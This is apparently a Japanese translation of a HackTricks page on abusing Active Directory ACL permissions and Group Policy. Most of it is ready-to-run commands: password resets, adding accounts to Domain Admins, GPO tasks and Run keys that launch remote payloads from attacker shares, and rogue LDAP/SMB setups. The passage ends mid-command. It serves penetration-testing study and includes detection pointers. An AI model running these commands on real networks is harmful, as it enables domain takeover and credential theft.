# <span class="translation-source-anchor" id="abusing-active-directory-aclsaces"></span>Active Directory ACL/ACEの悪用

{{#include ../../../banners/hacktricks-training.md}}

**このページは主に、次の記事で紹介されている手法をまとめたものです。** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces) **と** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)**。詳細については、元の記事をご覧ください。**<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

## BadSuccessor


{{#ref}}
BadSuccessor.md
{{#endref}}

削除済みオブジェクトのACLの悪用とアカウントの再アニメーションについては、[ADごみ箱からの復元](../privileged-groups-and-token-privileges.md#reanimating-a-deleted-account-through-delegated-acls)を参照してください。

## <span class="translation-source-anchor" id="genericall-rights-on-user"></span>**ユーザーに対するGenericAll権限**

この権限により、攻撃者は対象のユーザーアカウントを完全に制御できます。`Get-ObjectAcl`コマンドを使用して`GenericAll`権限を確認すると、攻撃者は次のことができます。

- **対象ユーザーのパスワードを変更する**：`net user <username> <password> /domain`を使用すると、攻撃者はユーザーのパスワードをリセットできます。
- Linuxでは、Sambaの`net rpc`を使用して、SAMR経由で同じ操作を行えます。<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Reset target user's password over SAMR from Linux
net rpc password <samAccountName> '<NewPass>' -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

- **アカウントが無効になっている場合は、UACフラグをクリアする**：`GenericAll`を使うと`userAccountControl`を編集できます。Linuxでは、BloodyADで`ACCOUNTDISABLE`フラグを削除できます。<sup>[[8]](#references)[[10]](#references)</sup>

```bash
bloodyAD --host <dc_fqdn> -d <domain> -u <user> -p '<pass>' remove uac <samAccountName> -f ACCOUNTDISABLE
```

- **ターゲット型Kerberoasting**：ユーザーのアカウントにSPNを割り当ててKerberoast可能な状態にし、RubeusとtargetedKerberoast.pyを使ってチケット付与チケット（TGT）のハッシュを抽出し、クラックを試みます。

```bash
Set-DomainObject -Credential $creds -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}
.\Rubeus.exe kerberoast /user:<username> /nowrap
Set-DomainObject -Credential $creds -Identity <username> -Clear serviceprincipalname -Verbose
```

- **ターゲット型ASREPRoasting**：ユーザーの事前認証を無効にし、アカウントをASREPRoastingに対して脆弱な状態にします。

```bash
Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
```

- **シャドウ資格情報／キー資格情報リンク**：ユーザーに対する`GenericAll`権限があれば、パスワードを変更せずに証明書ベースの資格情報を追加して、そのユーザーとして認証できます。詳細は次を参照してください。

{{#ref}}
shadow-credentials.md
{{#endref}}

## <span class="translation-source-anchor" id="genericall-rights-on-group"></span>**グループに対するGenericAll権限**

攻撃者が`Domain Admins`などのグループに対する`GenericAll`権限を持っている場合、この権限によってグループメンバーを操作できます。`Get-NetGroup`でグループの識別名を特定すると、攻撃者は次のことができます。

- **自分をDomain Adminsグループに追加する**：直接コマンドを実行するか、Active DirectoryやPowerSploitなどのモジュールを使用します。

```bash
net group "domain admins" spotless /add /domain
Add-ADGroupMember -Identity "domain admins" -Members spotless
Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"
```

- Linuxでは、グループに対するGenericAll/Writeメンバーシップ権限を持っている場合、BloodyADを使って任意のグループに自分を追加することもできます。対象のグループが「Remote Management Users」にネストされている場合、そのグループを受け入れるホストで直ちにWinRMアクセスを取得できます。<sup>[[8]](#references)</sup>

```bash
# Linux tooling example (BloodyAD) to add yourself to a target group
bloodyAD --host <dc-fqdn> -d <domain> -u <user> -p '<pass>' add groupMember "<Target Group>" <user>

# If the target group is member of "Remote Management Users", WinRM becomes available
netexec winrm <dc-fqdn> -u <user> -p '<pass>'
```

## <span class="translation-source-anchor" id="genericall--genericwrite--write-on-computeruser"></span>**コンピューター／ユーザーに対するGenericAll／GenericWrite／Write**

コンピューターオブジェクトまたはユーザーアカウントに対するこれらの権限があると、次のことが可能です。

- **Kerberosリソースベースの制約付き委任**：コンピューターオブジェクトを乗っ取ることができます。
- **シャドウ資格情報**：シャドウ資格情報を作成する権限を悪用して、コンピューターまたはユーザーアカウントになりすまします。

## <span class="translation-source-anchor" id="moving-an-object-into-inherited-ou-permissions"></span>オブジェクトを継承されたOU権限の適用範囲に移動する

ある経路では、**アカウントの移動権限**と**移動先OUから継承される書き込み権限**を組み合わせられます。どちらのプリンシパルも、最初はアカウントの機密属性を変更できない場合でも可能です。ソースオブジェクトの移動権限と移動先での`CreateChild`を確認し、オブジェクトを移動してから、有効なDACLを再確認します。たとえば、powerview.pyの`Set-DomainObjectDN -Identity <user> -DestinationDN 'OU=<destination>,DC=<domain>,DC=<tld>'`はユーザーを移動します。その後、そのOUに`GenericWrite`が継承されるよう設定された制御対象グループを使って、[シャドウ資格情報](shadow-credentials.md)を追加できます。移動しただけでは、継承される権限は作成されません。<sup>[[18]](#references)</sup>

OUに対する`GenericAll`はあるものの、適切な継承ACEがない場合は、`bloodyAD --host <dc> -d <domain> -k add genericAll 'OU=<destination>,DC=<domain>,DC=<tld>' <controlled-user>`を使ってその子孫オブジェクトにACEを追加できます。対象アカウントは個別にテストしてください。**AdminSDHolderで保護されたアカウントでは継承が無効になっている**ため、OUのACEは通常のユーザーには適用されても、保護されたユーザーには適用されないことがあります。[AdminSDHolderとSDProp](../privileged-groups-and-token-privileges.md#adminsdholder-group)を参照してください。<sup>[[18]](#references)</sup>

特権を持つスケジュール済みクリーンアップスクリプトが、攻撃者の影響を受けるACEに基づいてOUを選択し、その子孫に対して`Set-ADObject -Clear adminCount` **および** `$acl.SetAccessRuleProtection($False, $False)`を実行する場合、別の悪用経路が存在します。OUのDACLを変更できる場合は、スクリプトが調査するグループに必要な`ExtendedRight`または`GenericAll`のACEを付与します。さらに、タスクを実行できることを個別に確認してください。その後、特権タスクによって、以前は保護されていたアカウントの継承を再び有効にし、OUのACEを適用できるようになります。スクリプトの正確な内容、トリガーの実行権限、および適用後のDACLを確認してください。`adminCount`をクリアするだけでは継承は再び有効にならず、保護対象グループに所属し続けるアカウントはSDPropによって再び保護される場合があります。<sup>[[18]](#references)</sup>

## <span class="translation-source-anchor" id="writeproperty-on-group"></span>**グループに対するWriteProperty**

特定のグループ（例：`Domain Admins`）のすべてのオブジェクトに対する`WriteProperty`権限を持つユーザーは、次の操作ができます。

- **自分をDomain Adminsグループに追加する**：`net user`コマンドと`Add-NetGroupUser`コマンドを組み合わせて実行できます。この方法では、ドメイン内で権限を昇格できます。

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="self-self-membership-on-group"></span>**グループに対するSelf（自己メンバーシップ）**

この権限があると、グループメンバーシップを直接操作するコマンドを使って、攻撃者は`Domain Admins`などの特定のグループに自分を追加できます。次のコマンドを順に実行すると、自分を追加できます。

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="writeproperty-self-membership"></span>**WriteProperty（自己メンバーシップ）**

同様の権限で、グループに対する`WriteProperty`権限があれば、グループのプロパティを変更して自分を直接追加できます。この権限の確認と実行には、次のコマンドを使います。

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
net group "domain admins" spotless /add /domain
```

## **ForceChangePassword**

ユーザーに対して`User-Force-Change-Password`の`ExtendedRight`を持っていれば、現在のパスワードを知らなくてもパスワードをリセットできます。この権限の確認と悪用には、PowerShellやその他のコマンドラインツールを使用できます。対話型セッションや、非対話型環境向けのワンライナーなど、ユーザーのパスワードをリセットする方法はいくつかあります。コマンドには、単純なPowerShellの実行から、Linux上で`rpcclient`を使う方法まであり、攻撃手法の多様性を示しています。

```bash
Get-ObjectAcl -SamAccountName delegate -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainUserPassword -Identity delegate -Verbose
Set-DomainUserPassword -Identity delegate -AccountPassword (ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose
```

```bash
rpcclient -U KnownUsername 10.10.10.192
> setuserinfo2 UsernameChange 23 'ComplexP4ssw0rd!'
```

## <span class="translation-source-anchor" id="writeowner-on-group"></span>**グループに対するWriteOwner**

グループに対する`WriteOwner`権限があると攻撃者が確認した場合、グループの所有者を自分に変更できます。対象のグループが`Domain Admins`の場合は特に影響が大きく、所有者を変更することで、グループの属性やメンバーシップをより広範に制御できるようになります。このプロセスでは、`Get-ObjectAcl`を使って正しいオブジェクトを特定し、続いて`Set-DomainObjectOwner`を使って、SIDまたは名前を指定して所有者を変更します。

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainObjectOwner -Identity S-1-5-21-2552734371-813931464-1050690807-512 -OwnerIdentity "spotless" -Verbose
Set-DomainObjectOwner -Identity Herman -OwnerIdentity nico
```

## <span class="translation-source-anchor" id="genericwrite-on-user"></span>**ユーザーに対するGenericWrite**

この権限により、攻撃者はユーザーのプロパティを変更できます。具体的には、`GenericWrite`アクセス権があれば、攻撃者はユーザーのログオンスクリプトのパスを変更し、ユーザーのログオン時に悪意のあるスクリプトを実行させることができます。これは`Set-ADObject`コマンドを使って、対象ユーザーの`scriptpath`プロパティを攻撃者のスクリプトを指すように更新して実現します。

```bash
Set-ADObject -SamAccountName delegate -PropertyName scriptpath -PropertyValue "\\10.0.0.5\totallyLegitScript.ps1"
```

ユーザーの[`scriptPath`属性](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-ada3/c640630e-23ff-44e7-886f-16df9574039e)に限定された、より狭い`WriteProperty` ACEで十分な場合があります。`GenericWrite`は必要ありません。この属性への権限と、ドメインの`SYSVOL\<domain>\scripts`または`NETLOGON`ツリー内に書き込み可能なスクリプトを組み合わせたうえで、対象ユーザーがログオンしてそのスクリプトに到達する可能性を評価します。ログオン時に、そのユーザーのコンテキストでスクリプトが実行されます。有効なADのACLとファイル／共有のACLは個別に確認してください。一致するAllow ACEや書き込み可能なディレクトリだけでは、必要な経路がすべて揃っているとは言えません。

## <span class="translation-source-anchor" id="genericwrite-on-group"></span>**グループに対するGenericWrite**

この権限があると、攻撃者はグループメンバーシップを操作できます。たとえば、自分自身や他のユーザーを特定のグループに追加できます。この手順では、資格情報オブジェクトを作成し、それを使ってグループへのユーザーの追加または削除を行い、PowerShellコマンドでメンバーシップの変更を確認します。

```bash
$pwd = ConvertTo-SecureString 'JustAWeirdPwd!$' -AsPlainText -Force
$creds = New-Object System.Management.Automation.PSCredential('DOMAIN\username', $pwd)
Add-DomainGroupMember -Credential $creds -Identity 'Group Name' -Members 'username' -Verbose
Get-DomainGroupMember -Identity "Group Name" | Select MemberName
Remove-DomainGroupMember -Credential $creds -Identity "Group Name" -Members 'username' -Verbose
```

- Linuxでは、グループに対する`GenericWrite`があれば、Sambaの`net`でメンバーを追加／削除できます（PowerShell／RSATが使えない場合に便利です）。<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Add yourself to the target group via SAMR
net rpc group addmem "<Group Name>" <user> -U <domain>/<user>%'<pass>' -S <dc_fqdn>
# Verify current members
net rpc group members "<Group Name>" -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

## **WriteDACL + WriteOwner**

ADオブジェクトの所有者であり、そのオブジェクトに対する`WriteDACL`権限があると、攻撃者は自分自身にそのオブジェクトの`GenericAll`権限を付与できます。これはADSIを操作して行い、オブジェクトを完全に制御し、そのグループメンバーシップを変更できるようになります。ただし、Active Directoryモジュールの`Set-Acl`／`Get-Acl`コマンドレットを使ってこれらの権限を悪用しようとすると、制約があります。<sup>[[4]](#references)[[7]](#references)</sup>

```bash
$ADSI = [ADSI]"LDAP://CN=test,CN=Users,DC=offense,DC=local"
$IdentityReference = (New-Object System.Security.Principal.NTAccount("spotless")).Translate([System.Security.Principal.SecurityIdentifier])
$ACE = New-Object System.DirectoryServices.ActiveDirectoryAccessRule $IdentityReference,"GenericAll","Allow"
$ADSI.psbase.ObjectSecurity.SetAccessRule($ACE)
$ADSI.psbase.commitchanges()
```

### <span class="translation-source-anchor" id="writedaclwriteowner-quick-takeover-powerview"></span>WriteDACL／WriteOwnerによる迅速な乗っ取り（PowerView）

ユーザーまたはサービスアカウントに対する`WriteOwner`と`WriteDacl`があれば、PowerViewを使って完全な制御を取得し、古いパスワードを知らなくてもパスワードをリセットできます。

```powershell
# Load PowerView
. .\PowerView.ps1

# Grant yourself full control over the target object (adds GenericAll in the DACL)
Add-DomainObjectAcl -Rights All -TargetIdentity <TargetUserOrDN> -PrincipalIdentity <YouOrYourGroup> -Verbose

# Set a new password for the target principal
$cred = ConvertTo-SecureString 'P@ssw0rd!2025#' -AsPlainText -Force
Set-DomainUserPassword -Identity <TargetUser> -AccountPassword $cred -Verbose
```

Notes:
- `WriteOwner`しかない場合は、まず所有者を自分に変更する必要があるかもしれません。

```powershell
Set-DomainObjectOwner -Identity <TargetUser> -OwnerIdentity <You>
```

- パスワードをリセットした後、任意のプロトコル（SMB／LDAP／RDP／WinRM）でアクセスを検証してください。

## <span class="translation-source-anchor" id="replication-on-the-domain-dcsync"></span>**ドメインでのレプリケーション（DCSync）**

DCSync攻撃は、ドメイン上の特定のレプリケーション権限を利用してドメインコントローラーになりすまし、ユーザーの資格情報を含むデータを同期します。この強力な手法には、`DS-Replication-Get-Changes`のような権限が必要です。これにより、攻撃者はドメインコントローラーに直接アクセスすることなく、AD環境から機密情報を抽出できます。<sup>[[5]](#references)</sup> [**DCSync攻撃について詳しくはこちら。**](../dcsync.md)

## GPOの委任 <a href="#gpo-delegation" id="gpo-delegation"></a>

### <span class="translation-source-anchor" id="gpo-delegation-1"></span>GPO の委任

グループ ポリシー オブジェクト（GPO）の管理を委任すると、重大なセキュリティ リスクが生じる可能性があります。たとえば、`offense\spotless` などのユーザーに GPO の管理権限が委任されている場合、そのユーザーには **WriteProperty**、**WriteDacl**、**WriteOwner** などの権限が付与されている可能性があります。PowerView を使って特定できるように、これらのアクセス許可は悪用されるおそれがあります。`bash Get-ObjectAcl -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-gpo-permissions"></span>GPO のアクセス許可を列挙する

設定に問題のある GPO を特定するには、PowerSploit のコマンドレットを連結して使用できます。これにより、特定のユーザーが管理権限を持つ GPO を検出できます。`powershell Get-NetGPO | %{Get-ObjectAcl -ResolveGUIDs -Name $_.Name} | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`

**特定のポリシーが適用されているコンピューター**：特定の GPO が適用されるコンピューターを特定することで、影響を受ける可能性のある範囲を把握できます。`powershell Get-NetOU -GUID "{DDC640FF-634A-4442-BC2E-C05EED132F0C}" | % {Get-NetComputer -ADSpath $_}`

**特定のコンピューターに適用されているポリシー**：特定のコンピューターに適用されているポリシーを確認するには、`Get-DomainGPO` などのコマンドを使用できます。

**特定のポリシーが適用されている OU**：特定のポリシーの影響を受ける組織単位（OU）は、`Get-DomainOU` を使って特定できます。

GPO を列挙し、問題を見つけるには、[**GPOHound**](https://github.com/cogiceo/GPOHound) も使用できます。

### <span class="translation-source-anchor" id="abuse-gpo---new-gpoimmediatetask"></span>GPO の悪用 - New-GPOImmediateTask

設定に問題のある GPO を悪用すると、たとえば即時実行のスケジュール タスクを作成してコードを実行できます。影響を受けるマシンのローカル管理者グループにユーザーを追加し、権限を大幅に昇格させることもできます。

```bash
New-GPOImmediateTask -TaskName evilTask -Command cmd -CommandArguments "/c net localgroup administrators spotless /add" -GPODisplayName "Misconfigured Policy" -Verbose -Force
```

### <span class="translation-source-anchor" id="grouppolicy-module---abuse-gpo"></span>GroupPolicy モジュール - GPO の悪用

GroupPolicy モジュールがインストールされている場合、新しい GPO の作成とリンク、およびレジストリ値などの設定を通じて、影響を受けるコンピューターでバックドアを実行できます。この方法では、GPO を更新し、実行対象のコンピューターにユーザーがログインする必要があります。

```bash
New-GPO -Name "Evil GPO" | New-GPLink -Target "OU=Workstations,DC=dev,DC=domain,DC=io"
Set-GPPrefRegistryValue -Name "Evil GPO" -Context Computer -Action Create -Key "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" -ValueName "Updater" -Value "%COMSPEC% /b /c start /b /min \\dc-2\software\pivot.exe" -Type ExpandString
```

### <span class="translation-source-anchor" id="sharpgpoabuse---abuse-gpo"></span>SharpGPOAbuse - GPO の悪用

SharpGPOAbuse を使うと、新しい GPO を作成せずに、タスクの追加や設定の変更によって既存の GPO を悪用できます。このツールを使うには、既存の GPO を変更するか、RSAT ツールを使用して新しい GPO を作成してから変更を適用する必要があります。

```bash
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Install Updates" --Author NT AUTHORITY\SYSTEM --Command "cmd.exe" --Arguments "/c \\dc-2\software\pivot.exe" --GPOName "PowerShell Logging"
```

### <span class="translation-source-anchor" id="force-policy-update"></span>ポリシーを強制的に更新する

通常、GPO は約 90 分ごとに更新されます。この処理を早めるには、特に変更を適用した直後に、対象コンピューターで `gpupdate /force` コマンドを実行してポリシーをただちに更新できます。このコマンドを使うと、次回の自動更新を待たずに、GPO への変更が適用されます。

### <span class="translation-source-anchor" id="under-the-hood"></span>内部の仕組み

`Misconfigured Policy` などの特定の GPO に関連付けられたスケジュール タスクを確認すると、`evilTask` などのタスクが追加されていることを確認できます。これらのタスクは、システムの動作を変更したり、権限を昇格させたりするためのスクリプトやコマンドライン ツールを通じて作成されます。

`New-GPOImmediateTask` が生成する XML 構成ファイルには、実行するコマンドやトリガーなど、スケジュール タスクの詳細が示されています。このファイルは、GPO 内でスケジュール タスクを定義・管理する方法を示しており、ポリシーの適用時に任意のコマンドやスクリプトを実行する手段となります。

### <span class="translation-source-anchor" id="users-and-groups"></span>ユーザーとグループ

GPOを使用すると、対象システム上のユーザーおよびグループのメンバーシップを操作することもできます。Users and Groupsのポリシーファイルを直接編集することで、攻撃者はユーザーをローカルの`administrators`グループなどの特権グループに追加できます。これは、GPO管理権限の委任によって可能になります。この権限により、ポリシーファイルを変更して新しいユーザーを追加したり、グループメンバーシップを変更したりできます。

Users and GroupsのXML構成ファイルには、これらの変更の実装方法が記述されています。このファイルにエントリを追加すると、特定のユーザーに、影響を受けるシステム全体で昇格された権限を付与できます。この方法は、GPOの操作を通じて直接権限を昇格させる手段となります。

ローカルグループメンバーシップやユーザー権利などのセキュリティ設定については、適用されているGPOテンプレート（`Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf`）と、`SecEdit`ディレクトリのACLも確認してください。書き込み可能なディレクトリまたはファイルは、調査の手掛かりになります。変更が実際に反映されるかどうかは、SYSVOL共有への実効アクセス権、拒否ACLと継承ACL、グループポリシーコンテナーのアクセス許可、ポリシーの適用範囲、およびクライアントの更新によって決まります。「GPO Managers」という名前のグループに所属しているだけでは、編集権限があるとは限りません。[Microsoftのドキュメントでは、このテンプレートのパスと、グループポリシーコンテナーとテンプレートの分離について説明されています。](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-gpsb/a600273b-75fc-4ce7-a1a3-ae221e102e91)

さらに、ログオン／ログオフスクリプトの利用、自動実行用レジストリキーの変更、.msiファイルを使用したソフトウェアのインストール、サービス構成の編集など、コードを実行したり永続性を維持したりする追加の手法も検討できます。これらの手法を利用すると、GPOを悪用してさまざまな方法でアクセスを維持し、対象システムを制御できます。

### <span class="translation-source-anchor" id="redirecting-gpcgpt-retrieval-to-authenticated-rogue-services"></span>認証済みの不正サービスへのGPC/GPT取得先のリダイレクト

GPOは、メタデータを含むLDAP上の**グループポリシーコンテナー（GPC）** と、ポリシーファイルを含むSMBホスト上の**グループポリシーテンプレート（GPT）** で構成されます。更新時にクライアントはコンテナーの`gPLink`をたどり、参照先のGPCとその`gPCFileSysPath`を読み取ってから、そのUNCパスからGPTをダウンロードします。そのため、GPC自体、またはOU、サイト、ドメインの`gPLink`への書き込みアクセス権は、特権を伴うポリシー処理につながる可能性があります。<sup>[[12]](#references)[[13]](#references)[[14]](#references)[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gpcfilesyspath-poisoning-with-gpoddity"></span>GPOddityによる`gPCFileSysPath`のポイズニング

制御下のプリンシパルが対象GPCに書き込み可能な場合（直接、または**NTLMリレーによるLDAPへの書き込み**を通じて）、`gPCFileSysPath`を攻撃者がホストするUNCパスに置き換えます。[GPOddity](https://github.com/synacktiv/GPOddity)はLDAPの変更を自動化し、モジュールベースのポリシーファイルまたはグループポリシークライアントが次のアカウントとして実行するImmediate Taskを含む悪意のあるGPTを提供します。 `NT AUTHORITY\SYSTEM`.<sup>[[12]](#references)[[15]](#references)[[16]](#references)</sup>

現在のWindowsクライアントでは、匿名または資格情報を問わないSMB共有では不十分です。SMB Secure Negotiateでは認証の成功を証明する必要があるため、不正サービスはドメインIDを検証し、SMBセッションキーを導出して、応答に正しく署名する必要があります。組み込みモードでは、制御下のマシンアカウントとそのサービスキーを使ってGPOddityを構成し、`[COMMANDS]`セクションでコンピューター側またはユーザー側のペイロードを選択します。<sup>[[15]](#references)[[16]](#references)</sup>

```ini
[SMB]
smb-mode=embedded
smb-machine=SCAPY$
smb-ip=<attacker_ip>
smb-nt=<machine_nt_hash>
smb-share=gpoddity
smb-iface=eth0
```

```bash
python3 gpoddity.py --config config.ini -v
```

**ユーザーGPOの特殊なケース：** MS16-072適用後も、Windowsは**同じTCP接続**上に2つのSMB2セッションを作成します。ユーザーセッションは`GPT.INI`を読み取り、その後、コンピューターアカウントのセッションが`ScheduledTasks.xml`などの有効な構成を読み取ります。したがって、不正サーバーは認証状態、セッションキー、および署名キーをソケット単位ではなく、SMB2の`SessionId`単位で管理する必要があります。GPOddity/OUnedに組み込まれたScapyのフォークは、`SMBStreamSocketMultiplexing`と多重化対応の`SMBServer`を使ってこれを実装しています。単一セッションのImpacket/Scapyサーバーでは、誤った署名状態が再利用され、ユーザーポリシーで失敗します。<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gplink-poisoning-with-ouned"></span>OUnedによる`gPLink`のポイズニング

OU、サイト、またはドメインに対する`WriteGPLink`、`GenericWrite`、あるいは同等の制御権があれば、攻撃者はGPC DNが攻撃者の制御するLDAPホストによって提供されるリンクを追加できます。この手法は当初Petros Koutroumpisによって紹介されました。[OUned](https://github.com/synacktiv/OUned)はLDAPへの書き込みと、悪意のあるGPC/GPTの一連の処理を自動化します。<sup>[[13]](#references)[[14]](#references)[[17]](#references)</sup>

```text
[LDAP://cn={7B7D6B23-26F8-4E4B-AF23-F9B9005167F6},cn=policies,cn=system,DC=attacker,DC=corp,DC=com;0]
```

被害者はまず不正なLDAPサービスに認証し、`gPCFileSysPath`が不正なSMBサービスを指すGPCを受け取ります。その後、SMBに認証して、提供されたGPTを適用します。そのためOUnedには、LDAP SPNを持つアカウント、SMB用のHOST SPNを持つマシンアカウント（同じマシンアカウントで両方を満たせます）、およびポート389と445をオペレーターのホストに転送するDNS解決またはリバースフォワーディングが必要です。<sup>[[15]](#references)[[17]](#references)</sup>

```bash
python3 OUned.py --config config.ini -v
```

OUnedに組み込まれたScapy LDAPサーバーは、実際に制御されたサービスキーを使ってKerberos/SPNEGOを検証し、JSONから任意のGPCデータを提供します。空のJSONキーはrootDSEを表し、`base64:`プレフィックスはバイナリ値を表します。また、サーバーはadd/delete/modify/searchをサポートし、`BASE`、`LEVEL`、`SUBTREE`検索に対応します。保護なし、整合性保護、機密性保護のいずれもネゴシエートできます。これにより、別のWindowsコンポーネントが攻撃者の制御下にあるLDAP参照をたどりながら、認証済みLDAPを要求する場合にも、このサービスを再利用できます。<sup>[[15]](#references)</sup>

アカウントのパスワードをダミードメインに同期すれば、すべてのKerberosキーを再現できると考えてはいけません。RC4はパスワードから導出されますが、AESのstring-to-keyでは、プリンシパルのホスト名／ドメインから導出されるソルトも使用されます。実際のアカウントのAESキーを`KerberosSSP`に渡せば、マシンアカウントが自身で書き込み可能な`msDS-SupportedEncryptionTypes`を検知されやすい変更で書き換えてRC4を強制する必要がなくなります。<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-pivots"></span>検出の着眼点

`gPCFileSysPath`または`gPLink`の変更を、GPOバージョンの変更や新たなImmediate/Scheduled Task XMLと関連付けて調査します。想定外の命名コンテキストへのリンク、承認済みDC/SYSVOLの範囲外にあるUNCホスト、マシンアカウント名を別の宛先に向けるDNSレコード、通常とは異なるマシンアカウントのLDAP/CIFSサービスチケット、およびRC4を有効にする`msDS-SupportedEncryptionTypes`の変更を調査します。<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="cross-domain-site-gpo-linking-from-a-child-dc"></span>子 DC からドメイン間サイト GPO をリンクする

AD サイト オブジェクトは、ドメイン OU ではなく、フォレスト全体の構成名前付けコンテキストにあります。書き込み可能な子ドメイン DC 上で **SYSTEM** を制御できる場合、その DC のローカル構成レプリカを通じてサイトの `gPLink` に書き込めます。その後、子ドメインでホストされている GPO を、そのサイトに属する他のドメインのコンピューター（ルートドメイン DC を含む）に適用できます。これは、信頼関係を越えて SID をインジェクションする方法には依存しません。また、サイトに対する委任済みの `WriteGPLink` ACE を持つこととも異なります。子ドメイン管理者のトークンだけでは、必要なセキュリティ コンテキストになりません。<sup>[[19]](#references)[[20]](#references)</sup>

対象 DC のサイトを `Get-ADDomainController -Filter * -Server root.example | Select-Object HostName,Site` で特定します。<sup>[[23]](#references)</sup> 子ドメイン GPO を準備し、**コンピューター側**のアクションを設定します。たとえば、[上記](#abuse-gpo---new-gpoimmediatetask)で説明した即時タスクを設定します。GroupPolicyBackdoor では、コンピューター名のフィルターを使ってタスクを挿入できます。これにより、サイト内でタスクを実行するホストを限定できます。<sup>[[20]](#references)[[22]](#references)</sup> 対象コンピューターが子ドメイン GPO に対する **読み取り**および**グループ ポリシーの適用**の権限を持ち、LDAP と SMB 経由でその GPC/GPT にアクセスできることを確認します。<sup>[[20]](#references)[[24]](#references)</sup>

**子 DC 上で**SYSTEM として実行しているシェルから、`-Server` を指定して、同じ DC を `New-GPLink` の接続先にします。この指定をしないと、コマンドレットが別の DC に接続する場合があります。その DC では、子 DC のローカル SYSTEM SID にサイトへの書き込み権限がありません。`-Domain` を指定して、コマンドレットが子ドメイン内の GPO を解決するようにします。<sup>[[19]](#references)[[21]](#references)</sup>

```powershell
$siteDN = 'CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=root,DC=example'
New-GPLink -Name 'Controlled-Child-GPO' -Target $siteDN -Domain child.root.example -Server child-dc.child.root.example
Get-ADObject -Identity $siteDN -Server child-dc.child.root.example -Properties gPLink | Select-Object -ExpandProperty gPLink
```

構成パーティションのレプリケーションとポリシーの更新を待ち、その後、`gPLink` の値だけでなく、**対象 DC に適用されたポリシー**を確認します。ターゲットが子ドメインの GPO にアクセスできない場合、またはフィルタリングされている場合、この経路は失敗します。信頼境界のコンテキストについては、[フォレストの権限昇格](../#exploit-writeable-configuration-nc)を参照してください。<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="writegplink--unc-path-hijacking-arp-spoofing"></span>WriteGPLink + UNCパスのハイジャック（ARPスプーフィング）

OU／ドメインに対する`WriteGPLink`権限があれば、対象コンテナーの`gPLink`属性を変更し、GPO自体を編集せずに**既存のGPOを強制的に適用**させることができます。リンク先のGPOがすでに**UNCパス**（`\\HOST\share\...`）経由のリモートコンテンツを参照している場合、これは特に有効です。認証済みユーザーは**SYSVOL**を読み取れるため、オフラインで再利用可能なポリシーを探せます。<sup>[[11]](#references)</sup>

大まかな手順：

1. BloodHoundを使って、OUに対する`WriteGPLink`権限を持つプリンシパルを特定し、そのOU内のコンピューター／ユーザーを列挙します。
2. `SYSVOL`を読み取り専用で複製し、GPOを解析して、UNCパスを参照する**ソフトウェアのインストール**、**ドライブマッピング**（`Drives.xml`）、および**ログオン／スタートアップスクリプト**を探します。
3. DFS／ドメイン名前空間パスではなく、**ホスト名を直接指定するパス**（例：`\\DC02\share\pkg.msi`）を指すポリシーを優先します。ホスト名ベースのパスのほうが、L2スプーフィングでリダイレクトしやすいためです。
4. 選択したGPOのGUIDを対象OUの`gPLink`に追加し、被害者に既存のポリシーを処理させます。
5. 同じブロードキャストドメイン上でUNCホストをARPスプーフィングし、そのIPアドレスをローカルで割り当てて（`ip addr add <target_ip>/32 dev <iface>`）、被害者のSMBトラフィックが自分のホストに届くようにします。
6. 攻撃者のSMBサーバー（例：`smbserver.py`）で期待されるパス／ファイル名を提供し、通常のポリシー処理を待ちます。

`SYSVOL`の収集とGPOの照合の例：

```bash
mkdir -p /mnt/$DOMAIN/SYSVOL/
mount -t cifs -o username=$USER,password=$PASS,domain=$DOMAIN,ro "//$DC_IP/SYSVOL" "/mnt/$DOMAIN/SYSVOL/"
rsync -av --exclude="PolicyDefinitions" --update /mnt/$DOMAIN/SYSVOL .
python3 parse_sysvol.py software -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py drives -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py scripts -s <SYSVOL> -b <BloodHound_Folder>
```

既存のGPOを対象OUにリンクします：

```bash
python3 link_gpo.py -u <user> -p '<pass>' -d <domain> -dc-ip <dc_ip> \
